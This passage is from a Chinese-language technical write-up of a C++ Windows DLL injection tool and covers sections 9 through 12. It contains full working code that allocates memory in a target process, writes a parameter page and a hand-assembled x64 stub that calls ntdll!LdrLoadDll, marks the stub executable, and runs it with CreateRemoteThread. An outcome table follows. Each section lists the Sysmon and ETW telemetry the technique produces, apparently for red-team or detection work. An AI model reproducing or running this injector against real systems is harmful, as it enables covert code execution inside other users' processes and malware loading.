    auto releaseRemote = [&]() {
        VirtualFreeEx(proc, reinterpret_cast<LPVOID>(static_cast<uintptr_t>(remoteBase)), 0, MEM_RELEASE);
    };
    // 构造本地参数页并核对布局；任何失败都先释放远端页再抛异常
    std::vector<uint8_t> page;
    ParamLayout local;
    if (!packParamPage(pathW, remoteBase, page, local)) {
        releaseRemote();
        throw CardError(3, "E_VERIFY", "failed to pack parameter page");
    }
    try {
        validateParamLayout(local, remoteBase, pathW);
    } catch (...) {
        releaseRemote();
        throw;
    }
    layout = local;
    // 写入整页 4096 字节，包含 UNICODE_STRING、清零的 outSlot、保留区与 UTF-16 路径
    SIZE_T written = 0;
    if (!WriteProcessMemory(proc, reinterpret_cast<LPVOID>(static_cast<uintptr_t>(remoteBase)),
                            page.data(), page.size(), &written)) {
        DWORD e = GetLastError();
        releaseRemote();
        throwWin32(e, "WriteProcessMemory(param)");
    }
    // 短写说明目标内存状态异常或调用被截断，视为校验失败并回收远端页
    if (written != page.size()) {
        releaseRemote();
        throw CardError(3, "E_VERIFY", "short write on parameter page");
    }
    emitLog(kInfo, "INFO", "alloc.ok", 0,
            "remote block allocated: pages=2 protect=PAGE_READWRITE base=" + hexVal(remoteBase),
            nullptr, static_cast<long long>(kRemoteSize));
    emitLog(kDebug, "DEBUG", "layout.check", 0,
            "UNICODE_STRING layout ok: len=" + std::to_string(layout.length) +
            " max=" + std::to_string(layout.maximumLength) +
            " path_chars=" + std::to_string(layout.pathChars) + " path_off=0x20");
    emitLog(kInfo, "INFO", "param.write", 0,
            "parameter page written: UNICODE_STRING + outSlot + UTF-16 path",
            nullptr, static_cast<long long>(page.size()));
    return remoteBase;
}
```

条件：见卡头前提；本段另需对目标有 `PROCESS_VM_OPERATION`(0x8) 与 `PROCESS_VM_WRITE`(0x20)；`VirtualAllocEx` 分配 `MEM_COMMIT|MEM_RESERVE` 两页 `PAGE_READWRITE`，写入范围仅限该远端页；`UNICODE_STRING` 位于 `remoteBase+0x00` 且基址 64 KiB 对齐。
检测/噪声：`VirtualAllocEx`/`WriteProcessMemory` 对目标产生跨进程内存分配与写入（Sysmon 无独立内存事件，ETW-TI `NtAllocateVirtualMemory`/`NtWriteVirtualMemory` 与 EDR 行为遥测可见）；私有 RW 页含 `UNICODE_STRING` 与 UTF-16 路径，内存扫描可读出路径字符串；本段日志为控制端自产记录。

### 9. x64 调用桩生成与远端代码页写入

本段生成并写入两页布局中的第 1 页调用桩：`buildStub` 按 `Fixed`/`Row` 两种布局发字节码，`Fixed` 生成 `sub rsp,0x28; mov r8,rcx; xor ecx,ecx; xor edx,edx; lea r9,[rip+disp32]; mov rax,imm64; call rax; add rsp,0x28; ret`，`Row` 复现清单行字面写法 `mov rdx,rcx; xor ecx,ecx; xor r8d,r8d` 用于对照失败分支；`lea` 的 `disp32` 按目标地址计算并检查 `int32` 范围；`applyStub` 用 `WriteProcessMemory` 写桩、`VirtualProtectEx(PAGE_EXECUTE_READ)` 只把代码页提权，记录 `stub.build`/`stub.write`/`stub.protect`。

```cpp
// LdrLoadDll反射调用注入.cpp 第 9/12 段：x64 调用桩生成与远端代码页写入
// StubLayout：Fixed 为按真实 LdrLoadDll 签名的寄存器映射；Row 为逐字节复现清单行桩，仅用于失败对照。
enum class StubLayout { Fixed, Row };
// buildStub：生成 x64 机器码桩；stubAddr 为桩在目标内地址，outSlotAddr 为 outSlot 地址，ldrAddr 为 LdrLoadDll 绝对地址。
// Fixed：sub rsp,0x28; mov r8,rcx; xor ecx,ecx; xor edx,edx; lea r9,[rip+disp32]; mov rax,imm64; call rax; add rsp,0x28; ret
// Row：sub rsp,0x28; mov rdx,rcx; xor ecx,ecx; xor r8d,r8d; lea r9,[rip+disp32]; mov rax,imm64; call rax; add rsp,0x28; ret
std::vector<uint8_t> buildStub(StubLayout layout, uint64_t stubAddr, uint64_t outSlotAddr, uint64_t ldrAddr) {
    std::vector<uint8_t> code;
    // 小端发射辅助：单字节、32 位与 64 位立即数按 x64 小端字节序追加
    auto u8 = [&](uint8_t b) { code.push_back(b); };
    auto u32 = [&](uint32_t v) {
        for (int i = 0; i < 4; ++i) code.push_back(static_cast<uint8_t>((v >> (8 * i)) & 0xFF));
    };
    auto u64 = [&](uint64_t v) {
        for (int i = 0; i < 8; ++i) code.push_back(static_cast<uint8_t>((v >> (8 * i)) & 0xFF));
    };
    // sub rsp, 0x28：32 字节影子空间 + 对齐修正（入口 RSP%16==8 → call 前 RSP%16==0）
    u8(0x48); u8(0x83); u8(0xEC); u8(0x28);
    if (layout == StubLayout::Fixed) {
        // 真实签名：r8 = rcx(UNICODE_STRING)，rcx = NULL PathToFile，edx = 0 Flags
        u8(0x4C); u8(0x8B); u8(0xC1);  // mov r8, rcx
        u8(0x31); u8(0xC9);            // xor ecx, ecx
        u8(0x31); u8(0xD2);            // xor edx, edx
    } else {
        // 清单行字面写法：rdx = rcx（落入 Flags 位），r8d = 0（ModuleFileName 为空），将返回 STATUS_INVALID_PARAMETER
        u8(0x48); u8(0x89); u8(0xCA);  // mov rdx, rcx
        u8(0x31); u8(0xC9);            // xor ecx, ecx
        u8(0x45); u8(0x31); u8(0xC0);  // xor r8d, r8d
    }
    // lea r9, [rip+disp32]：r9 = &outSlot；disp 由目标 outSlot 与 lea 下一条指令地址决定
    const uint64_t leaNextRip = stubAddr + code.size() + 7;
    const int64_t disp64 = static_cast<int64_t>(outSlotAddr) - static_cast<int64_t>(leaNextRip);
    if (disp64 < INT32_MIN || disp64 > INT32_MAX)
        throw CardError(3, "E_VERIFY", "outSlot out of RIP-relative disp32 range");
    u8(0x4C); u8(0x8D); u8(0x0D);
    u32(static_cast<uint32_t>(static_cast<int32_t>(disp64)));
    // mov rax, imm64：把本机解析的 ntdll!LdrLoadDll 绝对地址装入 rax
    u8(0x48); u8(0xB8);
    u64(ldrAddr);
    // call rax；add rsp,0x28 恢复入口栈；ret 返回线程启动包装，RAX(NTSTATUS) 低 32 位成为线程退出码
    u8(0xFF); u8(0xD0);
    u8(0x48); u8(0x83); u8(0xC4); u8(0x28);
    u8(0xC3);
    return code;
}
// applyStub：生成调用桩并写入远端代码页（+0x1000），再以 VirtualProtectEx 改为 PAGE_EXECUTE_READ；返回桩字节数。
size_t applyStub(HANDLE proc, uint64_t remoteBase, StubLayout layout, uint64_t ldrAddr) {
    const uint64_t stubAddr = remoteBase + kOffStub;
    const uint64_t outSlotAddr = remoteBase + kOffOutSlot;
    std::vector<uint8_t> code = buildStub(layout, stubAddr, outSlotAddr, ldrAddr);
    // 桩必须非空且不越出第 1 页预留范围
    if (code.size() < 16 || code.size() > static_cast<size_t>(kRemoteSize - kOffStub))
        throw CardError(3, "E_VERIFY", "generated stub length out of range");
    // 写入第 1 页起始；短写按校验失败处理
    SIZE_T written = 0;
    if (!WriteProcessMemory(proc, reinterpret_cast<LPVOID>(static_cast<uintptr_t>(stubAddr)),
                            code.data(), code.size(), &written))
        throwWin32(GetLastError(), "WriteProcessMemory(stub)");
    if (written != code.size()) throw CardError(3, "E_VERIFY", "short write on stub page");
    // 只把第 1 页（代码桩）改为 RX，参数页保持 RW，减少私有可执行页面积
    DWORD oldProtect = 0;
    if (!VirtualProtectEx(proc, reinterpret_cast<LPVOID>(static_cast<uintptr_t>(stubAddr)),
                          kDataPageSize, PAGE_EXECUTE_READ, &oldProtect))
        throwWin32(GetLastError(), "VirtualProtectEx(stub)");
    const std::string mode = (layout == StubLayout::Fixed) ? "fixed" : "row";
    emitLog(kDebug, "DEBUG", "stub.build", 0,
            "stub built: mode=" + mode + " bytes=" + std::to_string(code.size()) +
            " hex=" + hexBytes(code));
    emitLog(kInfo, "INFO", "stub.write", 0,
            "stub written to remote code page: mode=" + mode +
            " start=" + hexVal(stubAddr) + " out_slot=" + hexVal(outSlotAddr),
            nullptr, static_cast<long long>(code.size()));
    emitLog(kInfo, "INFO", "stub.protect", 0,
            "stub page changed to PAGE_EXECUTE_READ old=" + hexVal(oldProtect) + " base=" + hexVal(stubAddr),
            nullptr, static_cast<long long>(code.size()));
    return code.size();
}
```

条件：见卡头前提；`LdrLoadDll` 地址须为目标进程同一映像中的有效地址（同机同架构同次启动通常成立）；`Fixed` 桩按真实签名映射参数，`Row` 桩只用于对照 `STATUS_INVALID_PARAMETER`；`VirtualProtectEx` 需要 `PROCESS_VM_OPERATION`。
检测/噪声：`WriteProcessMemory` 写私有页与 `VirtualProtectEx` 将 `RW(0x04)` 改为 `RX(0x20)` 会产生 ETW-TI `NtProtectVirtualMemory`（含 `BaseAddress`/`RegionSize`/`NewProtect`）与 EDR 行为遥测；目标内留下 1 页私有可执行内存，其内容为 `mov rax, imm64; call rax` 形态的短桩（调试日志 `stub.build` 输出其十六进制字节），代码页地址无模块归属；目标页保护翻转与 Sysmon 8 远线程起点相互印证。

### 10. 远端区域守卫、远线程调用、状态映射与结果读取

本段实现执行面与清理状态机：`RemoteRegionGuard` 在析构时按「确认线程结束且未要求保留」释放远端两页并记 `cleanup.freed`，`--keep-remote` 或线程状态未决时保留并记 `cleanup.keep`；`mapNtStatus` 把 `NTSTATUS` 映射为 D02 退出码与短码；`spawnAndCollect` 以 `CreateRemoteThread(桩, remoteUS)` 启动线程、`WaitForSingleObject` 等待、`GetExitCodeThread` 读 `NTSTATUS`、`ReadProcessMemory(outSlot)` 读 `HMODULE`，超时/等待失败将 `maybeInUse` 置位后抛出，确保不释放仍被线程引用的远端页。

```cpp
// LdrLoadDll反射调用注入.cpp 第 10/12 段：远端区域守卫、远线程调用、状态映射与结果读取
// RemoteRegionGuard：RAII 释放远端两页；若远线程可能仍在使用（maybeInUse）或 --keep-remote 则保留并记 cleanup.keep。
struct RemoteRegionGuard {
    HANDLE proc = nullptr;
    void* base = nullptr;
    bool keep = false;
    bool maybeInUse = false;
    ~RemoteRegionGuard() {
        if (!base) return;
        // 保留分支：记录原因，不释放远端页，避免误释正在执行或被线程引用的内存
        if (keep || maybeInUse) {
            emitLog(kInfo, "INFO", "cleanup.keep", 0,
                    std::string("remote pages kept: ") +
                    (maybeInUse ? "thread state unresolved" : "--keep-remote requested"));
            return;
        }
        // 仅在确认远线程已结束且未要求保留时释放；目标异常退出等失败场景记 WARN，不覆盖主退出码
        if (!VirtualFreeEx(proc, base, 0, MEM_RELEASE)) {
            emitLog(kWarn, "WARN", "cleanup.warn", 2, "VirtualFreeEx(remote) failed",
                    winErr(GetLastError()).c_str());
        } else {
            emitLog(kInfo, "INFO", "cleanup.freed", 0, "remote pages released");
        }
    }
};
// NtStatusInfo：NTSTATUS 到 D02 退出码、短码与符号名的映射结果。
struct NtStatusInfo {
    int code;
    const char* shortCode;
    const char* symbol;
};
// mapNtStatus：把 LdrLoadDll 返回的 32 位 NTSTATUS 映射为 D02 退出码与短码；未列出的状态归 E_INTERNAL(2)。
NtStatusInfo mapNtStatus(uint32_t st) {
    switch (st) {
        case kStatusSuccess: return {0, "E_OK", "STATUS_SUCCESS"};
        case kStatusDllNotFound: return {1, "E_NOT_FOUND", "STATUS_DLL_NOT_FOUND"};
        case kStatusInvalidParameter: return {1, "E_ARG", "STATUS_INVALID_PARAMETER"};
        case kStatusInvalidImageFormat: return {3, "E_VERIFY", "STATUS_INVALID_IMAGE_FORMAT"};
        case kStatusDllInitFailed: return {3, "E_VERIFY", "STATUS_DLL_INIT_FAILED"};
        case kStatusAccessDenied: return {4, "E_PERM", "STATUS_ACCESS_DENIED"};
        case kStatusAccessViolation: return {2, "E_INTERNAL", "STATUS_ACCESS_VIOLATION"};
        default: return {2, "E_INTERNAL", "STATUS_UNEXPECTED"};
    }
}
// RemoteCallResult：远线程调用结果；rawStatus 来自 GetExitCodeThread（桩返回的 NTSTATUS），hModule 来自 outSlot。
struct RemoteCallResult {
    uint32_t rawStatus = 0;
    HANDLE hModule = nullptr;
    DWORD threadId = 0;
    bool outRead = false;
    DWORD waitMs = 0;
};
// spawnAndCollect：CreateRemoteThread 以桩为入口、remoteUS 为参数，等待结束后读退出码与 outSlot；超时/等待失败保留远端页并抛出。
RemoteCallResult spawnAndCollect(HANDLE proc, uint64_t remoteBase, uint32_t timeoutMs,
                                 StubLayout layout, RemoteRegionGuard& region) {
    RemoteCallResult res;
    const uint64_t stubAddr = remoteBase + kOffStub;
    const uint64_t usAddr = remoteBase + kOffUnicodeString;
    // CreateRemoteThread：线程入口为远端桩，lpParameter 经 RCX 传入桩，outSlot 由桩用 lea 自行装入 r9
    const ULONGLONG t0 = GetTickCount64();
    HANDLE th = CreateRemoteThread(
        proc, nullptr, 0,
        reinterpret_cast<LPTHREAD_START_ROUTINE>(static_cast<uintptr_t>(stubAddr)),
        reinterpret_cast<LPVOID>(static_cast<uintptr_t>(usAddr)), 0, &res.threadId);
    if (!th) throwWin32(GetLastError(), "CreateRemoteThread");
    emitLog(kInfo, "INFO", "thread.created", 0,
            "remote thread created: tid=" + std::to_string(res.threadId) +
            " start=" + hexVal(stubAddr) + " param=" + hexVal(usAddr) +
            " mode=" + (layout == StubLayout::Fixed ? "fixed" : "row"));
    // 等待远线程进入有信号状态；超时或等待失败时线程可能仍在使用桩/参数页，不允许释放远端页
    DWORD w = WaitForSingleObject(th, timeoutMs);
    res.waitMs = static_cast<DWORD>(GetTickCount64() - t0);
    if (w == WAIT_TIMEOUT) {
        region.maybeInUse = true;
        CloseHandle(th);
        emitLog(kWarn, "WARN", "thread.timeout", 2,
                "remote thread wait timed out; remote pages kept", nullptr, -1, res.waitMs);
        throw CardError(2, "E_TIMEOUT", "remote thread did not exit before timeout");
    }
    if (w != WAIT_OBJECT_0) {
        const DWORD e = (w == WAIT_FAILED) ? GetLastError() : ERROR_GEN_FAILURE;
        region.maybeInUse = true;
        CloseHandle(th);
        emitLog(kWarn, "WARN", "thread.timeout", 2,
                "WaitForSingleObject failed; remote pages kept", winErr(e).c_str());
        throw CardError(2, "E_INTERNAL", "WaitForSingleObject failed: " + winErr(e));
    }
    // 线程已结束：先取退出码（低 32 位即 LdrLoadDll 返回的 NTSTATUS），失败时直接抛出且守卫可安全释放远端页
    DWORD code = 0;
    if (!GetExitCodeThread(th, &code)) {
        DWORD e = GetLastError();
        CloseHandle(th);
        throwWin32(e, "GetExitCodeThread");
    }
    res.rawStatus = static_cast<uint32_t>(code);
    // 读取 outSlot 的 8 字节 HMODULE；失败常见于目标因访问异常退出或句柄权限不足，记录错误码供调用方判定
    HANDLE hmod = nullptr;
    SIZE_T got = 0;
    if (ReadProcessMemory(proc, reinterpret_cast<LPCVOID>(static_cast<uintptr_t>(remoteBase + kOffOutSlot)),
                          &hmod, sizeof(hmod), &got) && got == sizeof(hmod)) {
        res.hModule = hmod;
        res.outRead = true;
    } else {
        emitLog(kWarn, "WARN", "outslot.warn", 2, "ReadProcessMemory(outSlot) failed",
                winErr(GetLastError()).c_str());
    }
    CloseHandle(th);
    emitLog(kInfo, "INFO", "thread.wait", 0, "remote thread exited", nullptr, -1, res.waitMs);
    emitLog(kInfo, "INFO", "status.read", 0,
            "stub returned NTSTATUS: status=" + hexVal(res.rawStatus));
    if (res.outRead) {
        emitLog(kDebug, "DEBUG", "outslot.read", 0,
                "outSlot read: hmodule=" + hexVal(static_cast<uint64_t>(reinterpret_cast<uintptr_t>(res.hModule))));
    }
    return res;
}
```

条件：见卡头前提；`CreateRemoteThread` 需要 `PROCESS_CREATE_THREAD`(0x2)，`ReadProcessMemory` 需要 `PROCESS_VM_READ`(0x10)，`VirtualFreeEx` 需要 `PROCESS_VM_OPERATION`(0x8)；线程入口为远端私有桩，参数为远端 `UNICODE_STRING` 地址。
检测/噪声：`CreateRemoteThread` 产生 Sysmon 8（`StartAddress` 落在无模块归属的私有页、`StartModule` 为空），`ReadProcessMemory` 与主句柄产生 Sysmon 10（`GrantedAccess` 含 `0x3A`）；ETW-TI 可见 `NtCreateThreadEx` 与目标线程退出码；超时分支线程可能仍存活，远端页保留并继续可被扫描，`cleanup.freed`/`cleanup.keep`/`cleanup.warn` 为控制端自产日志。

### 11. 离线自检、注入编排与 `run`

本段实现 `runSelftest`、`runInjection` 与 `run`。`runSelftest` 只在内存中以占位基址构造参数页、校验 `UNICODE_STRING` 字段并生成 `fixed`/`row` 两种桩字节，向 `stdout` 输出摘要与所选桩十六进制，不调用任何进程 API；`runInjection` 按清单行顺序串接预检、主句柄、`LdrLoadDll` 解析、参数页、调用桩与远线程调用，并持有 `ProcGuard` 与 `RemoteRegionGuard` 保证异常路径先释放远端页再关进程句柄；`run` 完成参数解析、四层配置、`config.loaded` 摘要与自检/注入分支。

```cpp
// LdrLoadDll反射调用注入.cpp 第 11/12 段：离线自检、注入编排与 run
// runSelftest：离线自检；内存构造参数页与两种桩字节并校验布局，向 stdout 打印摘要与桩十六进制，不调用任何进程 API。
int runSelftest(const Config& cfg) {
    emitLog(kInfo, "INFO", "selftest.begin", 0, "offline selftest started: no process touch");
    // 用 16 字节对齐的占位基址构造参数页，并核对 UNICODE_STRING 字段
    const uint64_t fakeBase = 0x100000000ull;
    std::vector<uint8_t> page;
    ParamLayout li;
    if (!packParamPage(cfg.injectDllW, fakeBase, page, li))
        throw CardError(3, "E_VERIFY", "selftest: failed to pack parameter page");
    validateParamLayout(li, fakeBase, cfg.injectDllW);
    // 用同一占位远端基址计算桩内 RIP 相对位移与绝对 LdrLoadDll 占位地址
    const uint64_t fakeStub = 0x7FF600001000ull;
    const uint64_t fakeBaseForStub = fakeStub - kOffStub;  // 0x7FF600000000
    const uint64_t fakeOut = fakeBaseForStub + kOffOutSlot;
    const uint64_t fakeLdr = 0x7FFB1234A2B0ull;
    std::vector<uint8_t> fixedStub = buildStub(StubLayout::Fixed, fakeStub, fakeOut, fakeLdr);
    std::vector<uint8_t> rowStub = buildStub(StubLayout::Row, fakeStub, fakeOut, fakeLdr);
    // 核对两种桩长度至少覆盖 sub/lea/mov/call/ret，且不超过代码页预留区
    if (fixedStub.size() < 16 || rowStub.size() < 16 ||
        fixedStub.size() > 128 || rowStub.size() > 128)
        throw CardError(3, "E_VERIFY", "selftest: stub length out of range");
    // 按 --stub-layout 选择展示的桩字节；摘要不含任何真实地址或进程信息
    const std::vector<uint8_t>& chosen = cfg.stubRowLayout ? rowStub : fixedStub;
    const std::string stubHex = hexBytes(chosen);
    std::printf("selftest ok: pid=%u dll=%s layout=%s stub_bytes=%zu row_bytes=%zu "
                "unicode_len=%u unicode_max=%u path_off=0x20 stub_off=0x1000 stub_hex=%s "
                "no_process_touch=1\n",
                cfg.targetPid, cfg.injectDllUtf8.c_str(),
                cfg.stubRowLayout ? "row" : "fixed", chosen.size(), rowStub.size(),
                static_cast<unsigned>(li.length), static_cast<unsigned>(li.maximumLength),
                stubHex.c_str());
    emitLog(kInfo, "INFO", "selftest.ok", 0, "offline selftest passed: layout and stub checked",
            nullptr, static_cast<long long>(chosen.size()));
    return 0;
}
// runInjection：预检 → 主句柄 → 解析 LdrLoadDll → 参数页/桩 → 远线程调用 → 状态映射；返回 D02 退出码 0–4。
int runInjection(const Config& cfg) {
    // 1) 只读预检：目标存在、非关键进程、原生 x64；失败在任何远端分配之前抛出
    precheckTarget(cfg.targetPid);
    // 2) 主句柄按清单行申请 0x3A；失败区分 PID 失效、权限不足与其他错误
    HANDLE proc = OpenProcess(kAccessInject, FALSE, cfg.targetPid);
    if (!proc) {
        DWORD e = GetLastError();
        if (e == ERROR_INVALID_PARAMETER) throw CardError(1, "E_ARG", "target pid invalid or exited");
        if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "OpenProcess(0x3A) denied");
        throw CardError(2, "E_INTERNAL", "OpenProcess(0x3A) failed: " + winErr(e));
    }
    // 进程句柄守卫：先于远端区域守卫声明，析构顺序为先释放远端页、再关进程句柄
    struct ProcGuard {
        HANDLE h;
        ~ProcGuard() { if (h) CloseHandle(h); }
    } procGuard{proc};
    emitLog(kDebug, "DEBUG", "openprocess.ok", 0,
            "process opened: pid=" + std::to_string(cfg.targetPid) + " access=0x3A");
    // 3) 解析本机 ntdll!LdrLoadDll 并探查序言；--strict-ldr 命中疑似钩子时抛出，尚未分配远端内存
    LdrApi api = resolveLdrLoadDll(cfg.strictLdr);
    // 4) 分配两页并写 UNICODE_STRING 参数页；失败会在 allocAndWriteParams 内回收远端页
    ParamLayout layout;
    uint64_t remoteBase = allocAndWriteParams(proc, cfg.injectDllW, layout);
    // 远端区域守卫：此后任何异常或正常返回都按状态释放或保留远端两页
    RemoteRegionGuard region;
    region.proc = proc;
    region.base = reinterpret_cast<void*>(static_cast<uintptr_t>(remoteBase));
    region.keep = cfg.keepRemote;
    // 5) 生成调用桩写入第 1 页并以 VirtualProtectEx 改为 RX；桩字节数用于 load.ok 日志
    const StubLayout layoutKind = cfg.stubRowLayout ? StubLayout::Row : StubLayout::Fixed;
    const size_t stubLen = applyStub(proc, remoteBase, layoutKind, api.ldrLoadDll);
    // 6) 建远线程、等待、读 NTSTATUS 与 outSlot；超时由子函数置 maybeInUse 保留远端页并抛出
    RemoteCallResult res = spawnAndCollect(proc, remoteBase, cfg.timeoutMs, layoutKind, region);
    // 7) 映射 NTSTATUS：成功分支要求 status=0 且 outSlot 可读且非 0，三者不一致按 E_VERIFY 拒绝
    NtStatusInfo info = mapNtStatus(res.rawStatus);
    if (info.code == 0) {
        if (!res.outRead)
            throw CardError(3, "E_VERIFY", "LdrLoadDll returned success but outSlot unreadable");
        if (res.hModule == nullptr)
            throw CardError(3, "E_VERIFY", "LdrLoadDll returned success but module handle is null");
        const uint64_t hmod = static_cast<uint64_t>(reinterpret_cast<uintptr_t>(res.hModule));
        emitLog(kInfo, "INFO", "load.ok", 0,
                "LdrLoadDll loaded DLL: status=" + hexVal(res.rawStatus) +
                " hmodule=" + hexVal(hmod) + " stub_bytes=" + std::to_string(stubLen) +
                " dll=" + cfg.injectDllUtf8, nullptr, -1, res.waitMs);
        emitLog(kInfo, "INFO", "done", 0, "LdrLoadDll reflective-call injection finished",
                nullptr, -1, res.waitMs);
        return 0;
    }
    // 非成功状态：按映射的退出码与短码写 load.fail（rc>=2 记 ERROR，参数/未找到/校验类记 WARN）
    const int failLvl = (info.code >= 2) ? kError : kWarn;
    const char* failLevel = (info.code >= 2) ? "ERROR" : "WARN";
    emitLog(failLvl, failLevel, "load.fail", info.code,
            "LdrLoadDll failed: status=" + hexVal(res.rawStatus) + " symbol=" + info.symbol +
            " pid=" + std::to_string(cfg.targetPid),
            (std::string(info.shortCode) + ": " + info.symbol).c_str());
    return info.code;
}
// run：程序主流程；解析参数 → 四层配置 → 记录 config.loaded 摘要 → 自检或注入编排；返回 D02 退出码 0–4。
int run(int argc, char** argv) {
    Options o = parseArgs(argc, argv);
    Config cfg = loadRuntimeConfig(o);
    // 摘要只记合并后的级别、PID、DLL 路径、超时与开关，不打印配置原文或 DLL 字节
    emitLog(kInfo, "INFO", "config.loaded", 0,
            "config loaded: pid=" + std::to_string(cfg.targetPid) +
            " dll=" + cfg.injectDllUtf8 + " log_level=" + cfg.logLevel +
            " timeout_ms=" + std::to_string(cfg.timeoutMs) +
            " stub_layout=" + (cfg.stubRowLayout ? "row" : "fixed") +
            " keep_remote=" + (cfg.keepRemote ? "1" : "0") +
            " strict_ldr=" + (cfg.strictLdr ? "1" : "0") +
            " selftest=" + (cfg.selftest ? "1" : "0") +
            " json_loaded=" + (cfg.jsonLoaded ? "true" : "false"));
    // --selftest 只做本地内存构造与布局校验，不接触任何进程
    if (cfg.selftest) return runSelftest(cfg);
    return runInjection(cfg);
}
```

条件：见卡头前提；`runInjection` 正式路径要求显式 `<TARGET_PID>` 与 `<INJECT_DLL>` 且 DLL 文件通过 PE 头校验；`--selftest` 允许使用占位符默认值，不调用 `OpenProcess`/`VirtualAllocEx`/`CreateRemoteThread`，仅在内存中校验布局与桩字节。
检测/噪声：自检只产生 `selftest.begin`/`selftest.ok` 日志与 `stdout` 摘要，不触发任何系统事件；正式注入路径在目标产生段 7–10 列出的 Sysmon 7/8/10、ETW-TI 与私有页；`load.ok`/`load.fail`/`done`/`cleanup.*` 是控制端自产日志，不写 DLL 内容。

### 12. 命名空间闭合、`main` 入口与异常兜底

本段闭合匿名命名空间并定义 `main`：调用 `run`，按 D02 第 5.1 节把 `CardError`、`std::exception` 与未知异常统一映射到退出码 0–4 并输出 `fatal` 日志。`CardError` 的 `shortCode` 与原因写入 `err`，不泄漏 DLL 字节、凭据与配置原文；远端区域守卫在 `runInjection` 栈展开时先于 `main` 捕获执行，异常路径同样释放或保留远端页。

```cpp
// LdrLoadDll反射调用注入.cpp 第 12/12 段：命名空间闭合、main 入口与异常兜底
}  // namespace

// main：程序入口；调用 run 并分层捕获 CardError、std::exception 与未知异常，统一输出 fatal 日志并返回 D02 退出码 0–4。
int main(int argc, char** argv) {
    // 业务逻辑、远端页清理与句柄关闭集中在 run / runInjection，main 只负责收口异常到日志与退出码
    try {
        return run(argc, argv);
    } catch (const CardError& e) {
        // 受控错误原样透传 code 与「shortCode: detail」；detail 不含 DLL 字节、凭据与配置原文
        emitLog(kError, "ERROR", "fatal", e.code, "aborted",
                (std::string(e.shortCode) + ": " + e.detail).c_str());
        return e.code;
    } catch (const std::exception& e) {
        // 未预期标准异常按 E_INTERNAL(2) 兜底；远端守卫已在栈展开时完成释放或保留
        emitLog(kError, "ERROR", "fatal", 2, "aborted: unexpected exception", e.what());
        return 2;
    } catch (...) {
        // 未知异常不回显内容，同样按 E_INTERNAL(2) 兜底
        emitLog(kError, "ERROR", "fatal", 2, "aborted: unknown exception");
        return 2;
    }
}
```

条件：见卡头前提；`main` 不直接调用任何 Win32 API，只依赖 `run` 返回或抛出的受控状态；`CardError` 之外的异常不改变退出码 2 的归类。
检测/噪声：成功路径不写 `fatal`，只写主流程 `load.ok`/`done` 与 `cleanup.*`；失败路径写 `fatal` 并带 `err`，`rc` 取 0–4，控制端日志不写 DLL 内容、远端内存字节与凭据。

## 预期行为与失败分支

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` | 打印用法，不读配置、不触碰目标与系统导出 | 0 | `E_OK` |
| `--selftest` | 按四层配置检查格式与日志级别，在内存中构造参数页、校验 `UNICODE_STRING` 布局并生成 `fixed`/`row` 两种桩，`stdout` 输出 `selftest ok: ... no_process_touch=1`；不打开进程、不分配远端内存、不建线程 | 0 | `E_OK`（`selftest.begin`/`selftest.ok`） |
| 正常 `fixed` 链路 | 预检 `OpenProcess(0x1000)` → 主句柄 `OpenProcess(0x3A)` → 解析 `ntdll!LdrLoadDll` → `VirtualAllocEx` 两页 RW → 写参数页（`UNICODE_STRING`/`outSlot`/UTF-16 全路径）→ 写 `fixed` 桩并将第 1 页改 `PAGE_EXECUTE_READ` → `CreateRemoteThread(桩, remoteUS)` → 等待结束 → `NTSTATUS=0` 且 `outSlot` 非 0 → 释放远端页（或 `--keep-remote` 保留）、关句柄 | 0 | `E_OK`（`alloc.ok`/`stub.protect`/`thread.created`/`load.ok`/`cleanup.freed`/`done`） |
| `--stub-layout row` 对照 | 桩把线程入口 `RCX` 放进 `RDX`（Flags 位）并把 `R8` 置 0（`ModuleFileName` 为空），`LdrLoadDll` 返回 `STATUS_INVALID_PARAMETER`（`0xC000000D`）；远端分配、写入、改保护、建线程与释放仍完成，但目标不加载 DLL | 1 | `E_ARG`（`load.fail`，无 `load.ok`） |
| DLL 文件不存在、依赖缺失或搜索失败 | 本地 PE 检查可在动作前拦截不存在文件；运行期远端返回 `STATUS_DLL_NOT_FOUND`（`0xC0000135`） | 1 | `E_NOT_FOUND`（`load.fail` 或 `fatal`） |
| `UNICODE_STRING` 对齐或长度错（如被改坏布局/绕过本地校验） | 远端返回 `STATUS_INVALID_PARAMETER`（`0xC000000D`），不加载 DLL；本卡正常路径在分配前由 `validateParamLayout` 拦截 | 1 或 3 | `E_ARG`（远端）或 `E_VERIFY`（本地） |
| 桩栈未 16 字节对齐（如手工改成 `sub rsp,0x20`/`0x30`） | `LdrLoadDll` 内对齐访存触发访问异常，靶线程退出码为 `STATUS_ACCESS_VIOLATION`（`0xC0000005`）或靶进程未处理异常终止；`ReadProcessMemory`/`VirtualFreeEx` 可能失败并记 `outslot.warn`/`cleanup.warn` | 2 | `E_INTERNAL`（`load.fail` 或 `fatal`、`cleanup.warn`） |
| `DllMain` 返回 `FALSE` 或初始化失败 | 远端返回 `STATUS_DLL_INIT_FAILED`（`0xC0000142`），系统卸载该 DLL | 3 | `E_VERIFY`（`load.fail`） |
| DLL 非 x64 PE32+ | 本地读取 PE 头即拒绝，不打开目标进程 | 3 | `E_VERIFY`（`fatal`） |
| 返回成功但 `outSlot` 为 0 或不可读 | 判定加载器状态不一致，按校验失败退出；远端页仍按已结束线程清理 | 3 | `E_VERIFY`（`fatal`） |
| `WaitForSingleObject` 超过 `--timeout-ms` | 记 `thread.timeout`，置 `maybeInUse` 保留远端两页（日志 `cleanup.keep: thread state unresolved`），关闭线程与进程句柄 | 2 | `E_TIMEOUT`（`fatal`） |
| `OpenProcess` 被拒（PPL/受保护/高完整性）或返回 `ERROR_INVALID_PARAMETER` | 权限拒绝退出 4，PID 不存在/已退出退出 1；不分配远端内存 | 4 或 1 | `E_PERM` / `E_ARG`（`fatal`） |
| `<TARGET_PID>` 为 0/4/当前进程或目标命中系统关键映像 | 配置或预检阶段拒绝，不分配任何远端内存 | 1 | `E_ARG`（`target.reject` 或 `fatal`） |
| 目标为 WOW64 32 位或非 AMD64 | 预检 `IsWow64Process2` 后拒绝，不分配远端内存 | 3 | `E_VERIFY`（`fatal`） |
| `ntdll!LdrLoadDll` 序言疑似被钩 | 默认记 `ldr.hook_suspect` 警告继续；`--strict-ldr` 下在分配远端内存前退出 | 3（严格）或继续 | `E_VERIFY`（`fatal`）或 `ldr.hook_suspect` 警告 |
